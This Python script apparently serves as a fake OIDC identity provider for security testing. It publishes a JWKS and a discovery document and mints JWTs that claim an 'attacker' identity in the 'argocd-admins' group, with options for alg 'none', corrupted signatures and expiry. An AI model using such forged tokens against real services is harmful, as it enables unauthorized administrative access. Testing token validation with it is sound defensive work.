import json, sys, os, base64, time
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization
import jwt

HERE = os.path.dirname(os.path.abspath(__file__))
KEY = os.path.join(HERE, 'idp_key.pem')
KID = 'msc-kube2-key'

def b64u(n):
    b = n.to_bytes((n.bit_length()+7)//8, 'big')
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def load_or_make():
    if not os.path.exists(KEY):
        k = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        open(KEY,'wb').write(k.private_bytes(serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
    return serialization.load_pem_private_key(open(KEY,'rb').read(), None)

def jwks():
    pub = load_or_make().public_key().public_numbers()
    return {"keys":[{"kty":"RSA","use":"sig","alg":"RS256","kid":KID,
                     "n":b64u(pub.n),"e":b64u(pub.e)}]}

if __name__ == '__main__':
    cmd = sys.argv[1]
    if cmd == 'jwks':
        print(json.dumps(jwks()))
    elif cmd == 'disco':
        issuer = sys.argv[2]
        print(json.dumps({
            "issuer": issuer,
            "authorization_endpoint": issuer+"/auth",
            "token_endpoint": issuer+"/token",
            "jwks_uri": issuer+"/keys",
            "userinfo_endpoint": issuer+"/userinfo",
            "response_types_supported":["id_token","code"],
            "subject_types_supported":["public"],
            "id_token_signing_alg_values_supported":["RS256"],
            "scopes_supported":["openid","profile","email","groups"],
            "claims_supported":["sub","iss","aud","exp","iat","groups","email","name"]
        }))
    elif cmd == 'mint':
        # mint <issuer> <aud> <alg> <bad_sig:0/1> [expired:0/1]
        issuer, aud, alg, bad = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]=='1'
        expired = len(sys.argv)>6 and sys.argv[6]=='1'
        now = int(time.time())
        claims = {"iss":issuer,"aud":aud,"sub":"attacker@example.com",
                  "email":"attacker@example.com","name":"Attacker",
                  "groups":["argocd-admins"],
                  "iat":now,"exp": now-3600 if expired else now+3600}
        if alg == 'none':
            h = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
            p = base64.urlsafe_b64encode(json.dumps(claims).encode()).rstrip(b'=').decode()
            print(h+'.'+p+'.')
        else:
            k = load_or_make()
            tok = jwt.encode(claims, k, algorithm=alg, headers={"kid":KID})
            if bad_sig := bad:
                parts = tok.split('.')
                sig = bytearray(base64.urlsafe_b64decode(parts[2]+'=='*2))
                sig[-1] ^= 0xFF
                parts[2] = base64.urlsafe_b64encode(bytes(sig)).rstrip(b'=').decode()
                tok = '.'.join(parts)
            print(tok)
